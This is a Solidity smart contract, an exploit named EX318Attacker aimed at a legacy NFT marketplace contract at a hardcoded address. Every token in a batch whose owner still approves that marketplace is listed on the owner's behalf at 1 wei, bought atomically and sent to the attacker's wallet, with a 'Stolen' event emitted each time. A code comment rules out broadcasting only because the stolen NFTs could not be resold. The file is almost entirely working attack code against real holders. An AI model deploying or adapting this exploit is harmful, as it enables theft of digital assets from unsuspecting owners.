// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface IERC721X {
    function ownerOf(uint256 tokenId) external view returns (address);
    function isApprovedForAll(address owner, address operator) external view returns (bool);
    function transferFrom(address from, address to, uint256 tokenId) external;
}

interface IMarketX {
    function listItem(address nftAddress, address seller, uint256 tokenId, uint256 price) external;
    function buyItem(address nftAddress, uint256 tokenId) external payable;
}

interface ISafeX {
    function masterCopy() external view returns (address);
    function getThreshold() external view returns (uint256);
}

/// @notice EX-318 NFPrompt legacy NftMarketplace v0 (0x203b) seller-spoof attacker.
///         Steals NFTs whose owner still granted ApprovalForAll to 0x203b by
///         listing them on the victim's behalf at 1 wei and buying atomically.
///         NO-GO economics: no observable exit market for NFPrompt NFTs; do not
///         broadcast unless you have an independent verified buyer.
contract EX318Attacker {
    address public constant NFT = 0x4cb680a2589d742c30556e359a352f9C511EeF54;
    address public constant LEGACY = 0x203B859Fc25E3b2A4E051B7524C7EC9733eA29E4;
    address public constant BENEFICIARY_SAFE = 0x9071CbbC6cF6AC7dE7cbAA5161878a6E3f902007;

    address public immutable owner;

    event Stolen(address indexed victim, uint256 indexed tokenId, uint256 paidWei);

    constructor(address owner_) {
        require(owner_ != address(0), "owner=0");
        owner = owner_;
    }

    /// @param tokenIds NFTs whose current owner has approved 0x203b.
    /// @dev Send msg.value == tokenIds.length (1 wei purchase price each).
    function attackMany(uint256[] calldata tokenIds) external payable {
        require(msg.sender == owner, "only owner");
        require(msg.value >= tokenIds.length, "need 1 wei per nft");

        // Warm the Gnosis Safe beneficiary proxy slot0 + singleton code/storage
        // so the legacy marketplace's 2300-gas transfer to the Safe succeeds.
        ISafeX(BENEFICIARY_SAFE).masterCopy();
        ISafeX(BENEFICIARY_SAFE).getThreshold();

        for (uint256 i = 0; i < tokenIds.length; i++) {
            uint256 id = tokenIds[i];
            address victim = IERC721X(NFT).ownerOf(id);
            require(victim != address(this) && victim != owner, "bad victim");
            require(IERC721X(NFT).isApprovedForAll(victim, LEGACY), "not approved");

            IMarketX(LEGACY).listItem(NFT, victim, id, 1);
            IMarketX(LEGACY).buyItem{value: 1}(NFT, id);

            // Deliver to the user EOA. transferFrom is used so any owner type works.
            IERC721X(NFT).transferFrom(address(this), owner, id);
            emit Stolen(victim, id, 1);
        }

        // Refund any excess BNB (normally none when msg.value == ids.length).
        uint256 dust = address(this).balance;
        if (dust > 0) {
            (bool ok, ) = payable(owner).call{value: dust}("");
            require(ok, "refund failed");
        }
    }

    function sweepBNB() external {
        require(msg.sender == owner, "only owner");
        uint256 bal = address(this).balance;
        if (bal > 0) {
            (bool ok, ) = payable(owner).call{value: bal}("");
            require(ok, "sweep failed");
        }
    }

    receive() external payable {}

    function onERC721Received(address, address, uint256, bytes calldata) external pure returns (bytes4) {
        return 0x150b7a02;
    }
}
